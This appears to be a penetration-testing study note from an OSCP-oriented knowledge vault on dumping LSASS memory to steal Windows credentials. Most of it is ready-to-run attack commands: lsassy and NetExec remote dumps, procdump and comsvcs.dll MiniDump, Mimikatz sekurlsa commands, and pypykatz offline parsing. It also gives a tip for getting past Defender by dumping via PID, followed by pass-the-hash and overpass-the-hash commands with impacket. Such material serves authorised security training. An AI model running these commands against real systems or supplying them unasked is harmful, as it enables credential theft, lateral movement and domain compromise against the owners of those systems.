# LSASS

## When

You have **local admin** (or SYSTEM) on a Windows host and want the credentials of the users who logged on to it.

## Goal

Dump the memory of `lsass.exe`, extract NTLM hashes and Kerberos keys, and reuse them for lateral movement.

## What you get

```text
NTLM hash of logged-on users     → pass-the-hash
Kerberos keys / tickets          → pass-the-ticket, overpass-the-hash
Cleartext password               → only if WDigest is enabled (rare on modern Windows)
```

> Modern Windows does not keep cleartext passwords in LSASS by default. Expect hashes, not passwords.

### Requirements

```text
Local Administrator or SYSTEM     # SeDebugPrivilege
LSASS not protected               # Credential Guard or RunAsPPL blocks the dump
AV/EDR not blocking the tool      # procdump and comsvcs are often flagged
```

## Attacks

### 1. From Kali (remote)

```shell
nxc smb <ip> -u <user> -p '<pass>' -M lsassy
```

> Runs the dump remotely and parses it. The account must be local admin on the target.

```shell
lsassy -u <user> -p '<pass>' -d <domain> <ip>
lsassy -u <user> -H <ntlm> -d <domain> <ip>
```

> `lsassy` alone gives more control than the NetExec module. `-H` uses an NTLM hash instead of a password.

### 2. From the target (procdump)

```cmd
procdump.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp
```

> `-ma` writes a full dump. `-accepteula` is required in a non-interactive shell.

```cmd
tasklist /fi "imagename eq lsass.exe"
procdump.exe -accepteula -ma <PID> C:\Windows\Temp\lsass.dmp
```

> Use the PID when Defender blocks the dump by process name. This is the most common workaround.

### 3. From the target (comsvcs.dll)

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID> C:\Windows\Temp\lsass.dmp full
```

> Built into Windows, no upload needed. Needs the LSASS PID and local admin. Heavily signatured: use it only when procdump is not available.

### 4. From the target (Mimikatz)

```powershell
.\mimikatz.exe
privilege::debug
sekurlsa::logonpasswords
sekurlsa::tickets /export
```

> `privilege::debug` engages `SeDebugPrivilege`; without it Mimikatz cannot read LSASS. `sekurlsa::tickets /export` writes the tickets as `.kirbi` files.

### 5. Parse the dump offline

```shell
pypykatz lsa minidump lsass.dmp
```

> Parses a `.dmp` on Kali, without running anything else on the target. This is the safest option: one file out, no tool execution.

```powershell
.\mimikatz.exe "sekurlsa::minidump lsass.dmp" "sekurlsa::logonpasswords" exit
```

> Same, with Mimikatz on a Windows host you control.

## After the dump

```shell
impacket-wmiexec -hashes :<ntlm> <domain>/<user>@<ip>
```

> Pass-the-hash with what you extracted. See [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash|Pass the Hash]].

```shell
impacket-getTGT <domain>/<user> -hashes :<ntlm> -dc-ip <dc-ip>
```

> Overpass-the-hash: turn the NTLM hash into a Kerberos TGT.

> A Domain Admin session on a workstation is the usual reason to dump LSASS. Check first with `nxc smb <ip> --sessions` or `PsLoggedOn`.

## Dangerous Settings

```text
Local admin on a host with DA sessions   # domain compromise
WDigest UseLogonCredential = 1           # cleartext passwords in memory
Credential Guard disabled                # LSASS dump works
No AV/EDR on the host                    # procdump runs unblocked
```

## Next

| Finding | Go to |
| --- | --- |
| NTLM hash | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash\|Pass the Hash]] |
| Kerberos ticket | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket\|Pass The Ticket]] |
| Domain Admin hash | dump the DC, read `proof.txt` |
| Need to find sessions first | [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/PsLoggedOn.exe\|PsLoggedOn]] |

## Related

- [[lsassy|lsassy]]
- [[pypykatz|pypykatz]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Tools/Mimikatz|Mimikatz]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash|Pass the Hash]]
